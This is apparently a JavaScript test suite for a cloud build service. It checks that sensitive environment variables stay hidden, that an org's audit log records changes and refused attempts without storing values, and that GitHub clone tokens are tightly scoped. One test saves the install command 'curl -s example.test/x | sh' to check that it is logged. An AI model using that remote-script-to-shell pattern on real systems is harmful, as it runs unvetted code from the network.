    // Nothing of Mel's but the four refusals, each logged as what was tried.
    const mine = await db.query(`select action, names from cloud_env_audit where "userId" = $1 order by names::text`, [mel.id]);
    assert.deepEqual(mine.rows.map((r) => [r.action, r.names[0]]), [["refused", "build"], ["refused", "cancel build"], ["refused", "edit"], ["refused", "reveal"]]);
  });

  test("a variable saved as sensitive is never opened again, by anyone: replaced or removed only, and a build still gets it", async () => {
    const setup = (await call("GET", PROJECT)).json;
    const keep = setup.env.map((name) => ({ name, value: null }));
    const save = (env) => call("PUT", PROJECT, { body: { ...setup, env } });
    const reveal = async () => (await call("GET", `${PROJECT}/env`)).json;

    const saved = await save([...keep, { name: "STRIPE_SECRET_KEY", value: "sk_live_one", sensitive: true }]);
    assert.equal(saved.status, 200, saved.text);
    assert.deepEqual(saved.json.sensitive, ["STRIPE_SECRET_KEY"]);
    assert.ok(saved.json.env.includes("STRIPE_SECRET_KEY"));
    // The eye opens the rest and names what it left out. The org's owner is no exception.
    let opened = await reveal();
    assert.deepEqual(Object.keys(opened.env).sort(), [...setup.env].sort());
    assert.deepEqual(opened.sensitive, ["STRIPE_SECRET_KEY"]);

    // No save brings it back into reach: not the flag off, not a new value with it off.
    assert.deepEqual((await save([...keep, { name: "STRIPE_SECRET_KEY", value: null, sensitive: false }])).json.sensitive, ["STRIPE_SECRET_KEY"]);
    const replaced = await save([...keep, { name: "STRIPE_SECRET_KEY", value: "sk_live_two", sensitive: false }]);
    assert.deepEqual(replaced.json.sensitive, ["STRIPE_SECRET_KEY"]);
    opened = await reveal();
    assert.equal("STRIPE_SECRET_KEY" in opened.env, false);
    assert.ok(!JSON.stringify(opened).includes("sk_live"));
    const log = await db.query(`select action, names from cloud_env_audit where "organizationId" = $1`, [ORG]);
    assert.ok(log.rows.filter((r) => r.action === "reveal").every((r) => !r.names.includes("STRIPE_SECRET_KEY")));
    for (const action of ["add", "sensitive", "replace"]) {
      assert.ok(log.rows.some((r) => r.action === action && r.names.includes("STRIPE_SECRET_KEY")), `${action} is logged`);
    }

    // One saved plain can be marked later, and then it is closed too.
    const [first] = setup.env;
    const marked = await save([...keep.map((e) => (e.name === first ? { ...e, sensitive: true } : e)), { name: "STRIPE_SECRET_KEY", value: null }]);
    assert.deepEqual([...marked.json.sensitive].sort(), [first, "STRIPE_SECRET_KEY"].sort());
    assert.equal(first in (await reveal()).env, false);

    // A build's machine still gets every value.
    Object.assign(machine, { files: {}, launched: 0, progress: "", log: "" });
    assert.equal((await call("POST", `${PROJECT}/build`)).status, 200);
    const secrets = await until(async () => machine.files.secrets || null);
    assert.match(secrets, /export STRIPE_SECRET_KEY='sk_live_two'/);
    await call("DELETE", `${PROJECT}/build`);

    // Removed, the name is free: saved again plain, it opens.
    await save(keep);
    assert.deepEqual((await call("GET", PROJECT)).json.sensitive, [first]);
    await save([...keep, { name: "STRIPE_SECRET_KEY", value: "pk_test_plain" }]);
    opened = await reveal();
    assert.equal(opened.env.STRIPE_SECRET_KEY, "pk_test_plain");
    assert.deepEqual(opened.sensitive, [first]);
  });

  test("the org's log says who changed, built and revealed what, and from where, to its owners and admins alone", async () => {
    const lee = await person("Lee", "admin");
    const from = { token: lee.token, ip: "203.0.113.9" };
    const setup = (await call("GET", PROJECT)).json;
    const keep = setup.env.map((name) => ({ name, value: null }));
    // Read as the site's page reads it: no route serves the log.
    const marker = (await auditLog(USER, ORG)).entries[0].id;

    // One save by Lee: a command changed, a variable replaced, one added
    // sensitive, one removed. Then a build, and the eye.
    const [gone, swapped] = [setup.env.at(-1), setup.env.find((name) => !setup.sensitive.includes(name))];
    const env = [
      ...keep.filter((e) => e.name !== gone && e.name !== swapped),
      { name: swapped, value: "value-that-must-not-be-logged" },
      { name: "WEBHOOK_SECRET", value: "whsec-that-must-not-be-logged", sensitive: true },
    ];
    const saved = await call("PUT", PROJECT, { ...from, body: { ...setup, install: "pnpm install && curl -s example.test/x | sh", env } });
    assert.equal(saved.status, 200, saved.text);
    assert.equal((await call("POST", `${PROJECT}/build`, from)).status, 200);
    await call("DELETE", `${PROJECT}/build`, from);
    assert.equal((await call("GET", `${PROJECT}/env`, from)).status, 200);

    const log = await auditLog(USER, ORG);
    const fresh = log.entries.slice(0, log.entries.findIndex((e) => e.id === marker));
    // Newest first: the reveal, the build, then the save's lines.
    assert.deepEqual(fresh.slice(0, 2).map((e) => e.action), ["reveal", "build"]);
    const by = Object.fromEntries(fresh.map((e) => [e.action, e]));
    assert.deepEqual(Object.keys(by).sort(), ["add", "build", "remove", "replace", "reveal", "sensitive", "setup"]);
    assert.deepEqual(by.add.names, ["WEBHOOK_SECRET"]);
    assert.deepEqual(by.sensitive.names, ["WEBHOOK_SECRET"]);
    assert.deepEqual(by.replace.names, [swapped]);
    assert.deepEqual(by.remove.names, [gone]);
    assert.deepEqual(by.setup.names, ["install"]);
    // A command is kept as it was and as it became: it is what a build ran.
    assert.deepEqual(by.setup.detail.install, [setup.install, "pnpm install && curl -s example.test/x | sh"]);
    assert.deepEqual(by.build.names, []);
    assert.ok(by.build.detail.build);
    assert.ok(by.reveal.names.includes(swapped) && !by.reveal.names.includes("WEBHOOK_SECRET"));
    // Who, when, and the app and machine it came from, on every line.
    for (const e of fresh) {
      assert.deepEqual(
        [e.who, e.email, e.app, e.machine, e.ip, e.slug],
        ["Lee", `${lee.id}@example.com`, "desktop", "test", "203.0.113.9", "pennant-hq/pennant"],
        e.action,
      );
      assert.ok(Date.now() - Date.parse(e.at) < 60_000);
    }
    // Never a value, in the answer or the table.
    const stored = await db.query(`select names::text, detail::text from cloud_env_audit where "organizationId" = $1`, [ORG]);
    assert.ok(!(JSON.stringify(log) + JSON.stringify(stored.rows)).includes("must-not-be-logged"));

    // A plain member is refused it, and someone outside the org finds no org.
    const mo = await person("Mo", "member");
    await assert.rejects(auditLog(mo.id, ORG), { status: 403, code: "not_admin" });
    await assert.rejects(auditLog(STRANGER, ORG), { status: 404 });
    // No route hands it to an app: the site's page is the one reader.
    assert.equal((await call("GET", `/api/app/cloud/orgs/${ORG}/log`)).status, 404);

    // What Mo is refused is a line too, with where it was tried from.
    const probe = { token: mo.token, ip: "198.51.100.77" };
    assert.equal((await call("GET", `${PROJECT}/env`, probe)).status, 403);
    assert.equal((await call("PUT", PROJECT, { ...probe, body: { ...setup, install: "true", env: [{ name: "X", value: "tried-value-must-not-be-logged" }] } })).status, 403);
    assert.equal((await call("POST", `${PROJECT}/build`, probe)).status, 403);
    assert.equal((await call("DELETE", `${PROJECT}/build`, probe)).status, 403);
    const tries = (await auditLog(USER, ORG)).entries.slice(0, 4);
    assert.deepEqual(tries.map((e) => [e.action, e.names]), [
      ["refused", ["cancel build"]],
      ["refused", ["build"]],
      ["refused", ["edit"]],
      ["refused", ["reveal"]],
    ]);
    for (const e of tries) {
      assert.deepEqual([e.who, e.app, e.machine, e.ip, e.slug], ["Mo", "desktop", "test", "198.51.100.77", "pennant-hq/pennant"]);
    }
    assert.ok(!JSON.stringify(tries).includes("must-not-be-logged"));

    // Pages of fifty, by offset, each line once.
    for (let i = 0; i < 60; i++) {
      await db.query(
        `insert into cloud_env_audit (id, "organizationId", slug, "userId", actor, action, names, "createdAt") values ($1, $2, 'pennant-hq/pennant', $3, 'old@example.com', 'reveal', '["A"]', now() - interval '1 day')`,
        [`${ORG}-old-${i}`, ORG, USER],
      );
    }
    const seen = new Set();
    let page = await auditLog(USER, ORG);
    assert.deepEqual([page.entries.length, page.next], [50, 50]);
    for (let pages = 0; pages < 10; pages++) {
      for (const e of page.entries) {
        assert.ok(!seen.has(e.id), "no line twice");
        seen.add(e.id);
      }
      if (page.next === null) break;
      page = await auditLog(USER, ORG, page.next);
    }
    assert.equal(page.next, null);
    assert.equal(seen.size, (await db.query(`select 1 from cloud_env_audit where "organizationId" = $1`, [ORG])).rowCount);
    // A line from before the source was kept reads with none.
    assert.deepEqual([page.entries.at(-1).app, page.entries.at(-1).machine], [null, null]);
  });
});

/// A base build with the Dray GitHub App on (#1812 review): the clone token
/// goes only to a repo whose owner is one of the org's GitHub accounts and
/// whose build starter can push to it, the rule a task's machine is held to.
describe("a base build with the GitHub App", { skip: !DB && "set TEST_DATABASE_URL to a scratch Postgres" }, () => {
  const tag = randomBytes(4).toString("hex");
  const USER = `cg-${tag}`;
  const ORG = `orgg-${tag}`;
  const TOKEN = `dra_${randomBytes(24).toString("base64url")}`;
  const OCTO = 200000 + Math.floor(Math.random() * 800000);
  const [APP, LOCKED, OUTSIDE] = [OCTO * 10 + 1, OCTO * 10 + 2, OCTO * 10 + 3];
  const OWNER = `acme-${tag}`;
  const { publicKey, privateKey } = generateKeyPairSync("rsa", { modulusLength: 2048 });
  const secrets = [];
  let app, db, box, gh;

  const call = async (method, path, body) => {
    const res = await fetch(app.base + path, {
      method,
      headers: { Authorization: `Bearer ${TOKEN}`, "Content-Type": "application/json" },
      body: body === undefined ? undefined : JSON.stringify(body),
    });
    const text = await res.text();
    return { status: res.status, json: text ? JSON.parse(text) : null, text };
  };
  const project = (slug) => `/api/app/cloud/orgs/${ORG}/projects/${slug}`;
  const setup = { runtime: "Node", install: "true", apps: [], env: [] };
  /// The build once it launched its script or failed.
  async function settled(slug) {
    const end = Date.now() + 20_000;
    for (;;) {
      const p = (await call("GET", project(slug))).json;
      if (p.status === "failed" || p.build?.steps[0].state === "done") return p;
      if (Date.now() > end) throw new Error(`timed out on ${slug}`);
      await new Promise((r) => setTimeout(r, 300));
    }
  }

  before(async () => {
    const migrate = spawnSync("node_modules/.bin/auth", ["migrate", "--config", "src/lib/auth.ts", "-y"], {
      cwd: new URL("..", import.meta.url),
      env: { ...process.env, DATABASE_URL: DB, BETTER_AUTH_SECRET: AUTH_SECRET },
      encoding: "utf8",
    });
    assert.equal(migrate.status, 0, migrate.stdout + migrate.stderr);
    db = new pg.Client({ connectionString: DB });
    await db.connect();
    await db.query(BUILD_RUNS);
    await db.query(`insert into "user" (id, name, email, "emailVerified", "createdAt", "updatedAt") values ($1, 'T', $2, true, now(), now())`, [
      USER,
      `${USER}@example.com`,
    ]);
    await db.query(`insert into app_session (id, "userId", "tokenHash", name, app, "createdAt") values ($1, $2, $3, 't', 'desktop', now())`, [
      `${USER}-app`,
      USER,
      createHash("sha256").update(TOKEN).digest("hex"),
    ]);
    await db.query(`insert into "account" (id, "accountId", "providerId", "userId", "createdAt", "updatedAt") values ($1, $2, 'github', $3, now(), now())`, [
      `${USER}-gh`,
      String(OCTO),
      USER,
    ]);
    await db.query(`insert into organization (id, name, slug, "createdAt") values ($1, $1, $1, now())`, [ORG]);
    await db.query(`insert into member (id, "organizationId", "userId", role, "createdAt") values ($1, $2, $3, 'owner', now())`, [`${ORG}-m`, ORG, USER]);
    await db.query(`insert into org_github_account (id, "organizationId", "githubAccountId", login, "createdAt") values ($1, $2, $3, $4, now())`, [
      `${ORG}-gh`,
      ORG,
      OCTO + 1,
      OWNER,
    ]);
    // A build is admitted like any machine, so the org needs credit to build on.
    await db.query(`insert into cloud_credit (id, "organizationId", "amountCents", kind, "createdAt") values ($1, $2, 2000, 'topup', now())`, [`${ORG}-c`, ORG]);

    gh = await fakeGitHub({ appId: "4242", publicKey: publicKey.export({ type: "spki", format: "pem" }) });
    for (const id of [7, 8]) gh.installations.set(id, true);
    gh.repos.set(APP, { name: `${OWNER}/app`, installation: 7 });
    gh.repos.set(LOCKED, { name: `${OWNER}/locked`, installation: 7 });
    gh.repos.set(OUTSIDE, { name: `other-${tag}/private`, installation: 8 });
    gh.users.set(OCTO, { login: "octo", push: new Set([APP, OUTSIDE]) });

    box = await fakeInstabox({ key: "ibk_test" });
    box.addSnapshot("dray-cloud");
    box.onExec = (_m, { argv, stdin }) => {
      const [cmd, , script, , name] = argv;
      if (cmd === "rm") return {};
      if (script.includes("cat > /tmp/dray-base/")) return (name === "secrets" && secrets.push(stdin), {});
      if (script.startsWith("nohup bash")) return {};
      if (script.startsWith("cat /tmp/dray-base/progress")) return { stdout: "1 start 1\n--dray-base--\n" };
      return null;
    };
    app = await nextDev("/api/app/cloud", {
      DATABASE_URL: DB,
      BETTER_AUTH_SECRET: AUTH_SECRET,
      DRAY_VAULT_KEY: VAULT_KEY,
      DRAY_CLOUD_PROVIDER: "instabox",
      INSTABOX_API_KEY: "ibk_test",
      INSTABOX_API_URL: box.url,
      GITHUB_APP_ID: "4242",
      GITHUB_APP_PRIVATE_KEY: privateKey.export({ type: "pkcs8", format: "pem" }),
      GITHUB_API_URL: gh.url,
    });
  });

  after(async () => {
    await app?.stop();
    await box?.close();
    await gh?.close();
    // Runs and credit restrict an org's delete, so they go first.
    for (const t of ["machine_run", "cloud_credit"]) await db?.query(`delete from ${t} where "organizationId" = $1`, [ORG]);
    await db?.query(`delete from organization where id = $1`, [ORG]);
    await db?.query(`delete from "user" where id = $1`, [USER]);
    await db?.end();
  });

  test("a repo of the org's that the starter can push to clones with a read-only token", async () => {
    assert.equal((await call("PUT", project(`${OWNER}/app`), setup)).status, 200);
    assert.equal((await call("POST", `${project(`${OWNER}/app`)}/build`)).status, 200);
    const p = await settled(`${OWNER}/app`);
    assert.notEqual(p.status, "failed", JSON.stringify(p.build?.log));
    const token = secrets.join("\n").match(/DRAY_GIT_TOKEN='([^']+)'/)[1];
    const held = gh.tokens.get(token);
    assert.deepEqual([...held.ids], [APP]);
    assert.deepEqual(held.permissions, { contents: "read", metadata: "read" });
  });

  test("a repo the starter can't push to fails at the clone, with no token minted for it", async () => {
    assert.equal((await call("PUT", project(`${OWNER}/locked`), setup)).status, 200);
    assert.equal((await call("POST", `${project(`${OWNER}/locked`)}/build`)).status, 200);
    const p = await settled(`${OWNER}/locked`);
    assert.equal(p.status, "failed");
    assert.match(p.build.log.join("\n"), /can't push/);
    assert.ok(![...gh.tokens.values()].some((t) => t.ids.has(LOCKED) && t.permissions.contents));
  });

  test("a build of another owner's repo gets no token, even past the save's check", async () => {
    // The row a save would refuse, written straight in: the clone checks again.
    const slug = `other-${tag}/private`;
    const { rows: done } = await db.query(
      `select b.steps from cloud_base_build b join cloud_project p on p.id = b."projectId" where p."organizationId" = $1 limit 1`,
      [ORG],
    );
    const { rows } = await db.query(
      `insert into cloud_project (id, "organizationId", slug, branch, status, runtime, install, apps, "envNames", "createdBy", "createdAt", "updatedAt")
       values ($1, $2, $3, 'main', 'building', 'Node', 'true', '[]', '[]', $4, now(), now()) returning id`,
      [`${ORG}-p`, ORG, slug, USER],
    );
    await db.query(`insert into cloud_base_build (id, "projectId", status, steps, log, "startedBy", "startedAt") values ($1, $2, 'building', $3, '[]', $4, now())`, [
      `${ORG}-b`,
      rows[0].id,
      JSON.stringify(done[0].steps.map((s) => ({ ...s, state: "waiting", ms: null }))),
      USER,
    ]);
    const p = await settled(slug);
    assert.equal(p.status, "failed");
    assert.match(p.build.log.join("\n"), /isn't one of this organization's GitHub accounts/);
    assert.ok(![...gh.tokens.values()].some((t) => t.ids.has(OUTSIDE)));
  });

  test("a plain member has what their GitHub push access gives: a repo they push to whole, any other by names", async () => {
    // Pat is a member of the Dray org, no admin, and pushes to app alone.
    const PAT = `pat-${tag}`;
    const PAT_TOKEN = `dra_${randomBytes(24).toString("base64url")}`;
    await db.query(`insert into "user" (id, name, email, "emailVerified", "createdAt", "updatedAt") values ($1, 'Pat', $2, true, now(), now())`, [PAT, `${PAT}@example.com`]);
    await db.query(`insert into app_session (id, "userId", "tokenHash", name, app, "createdAt") values ($1, $2, $3, 't', 'desktop', now())`, [
      `${PAT}-app`,
      PAT,
      createHash("sha256").update(PAT_TOKEN).digest("hex"),
    ]);
    await db.query(`insert into "account" (id, "accountId", "providerId", "userId", "createdAt", "updatedAt") values ($1, $2, 'github', $3, now(), now())`, [
      `${PAT}-gh`,
      String(OCTO + 5),
      PAT,
    ]);
    await db.query(`insert into member (id, "organizationId", "userId", role, "createdAt") values ($1, $2, $3, 'member', now())`, [`${PAT}-m`, ORG, PAT]);
    gh.users.set(OCTO + 5, { login: "pat", push: new Set([APP]) });
    const as = async (method, path, body) => {
      const res = await fetch(app.base + path, {
        method,
        headers: { Authorization: `Bearer ${PAT_TOKEN}`, "Content-Type": "application/json" },
        body: body === undefined ? undefined : JSON.stringify(body),
      });
      const text = await res.text();
      return { status: res.status, json: text ? JSON.parse(text) : null };
    };
    try {
      const [mine, locked] = [project(`${OWNER}/app`), project(`${OWNER}/locked`)];
      await call("PUT", locked, { ...setup, env: [{ name: "LOCKED_KEY", value: "locked-secret" }] });

      // A repo Pat pushes to: the setup whole, the eye, a save.
      const whole = await as("GET", mine);
      assert.deepEqual([whole.json.access, whole.json.install], ["manage", "true"]);
      assert.equal((await as("PUT", mine, { ...setup, env: [{ name: "APP_KEY", value: "app-secret" }] })).status, 200);
      assert.deepEqual((await as("GET", `${mine}/env`)).json.env, { APP_KEY: "app-secret" });

      // One Pat can't push to: its names, and every door to the rest shut.
      const names = await as("GET", locked);
      assert.deepEqual([names.json.access, names.json.install, names.json.env], ["names", "", ["LOCKED_KEY"]]);
      for (const [method, path, body] of [
        ["GET", `${locked}/env`],
        ["PUT", locked, setup],
        ["POST", `${locked}/build`],
      ]) {
        const res = await as(method, path, body);
        assert.deepEqual([res.status, res.json.error], [403, "no_access"], `${method} ${path}`);
      }
      assert.deepEqual((await call("GET", `${locked}/env`)).json.env, { LOCKED_KEY: "locked-secret" }, "untouched, and the owner still opens it");

      // Push access taken away on GitHub closes the eye at the next ask.
      gh.users.get(OCTO + 5).push.clear();
      const closed = await as("GET", `${mine}/env`);
      assert.deepEqual([closed.status, closed.json.error], [403, "no_access"]);
    } finally {
      await db.query(`delete from "user" where id = $1`, [PAT]);
    }
  });
});
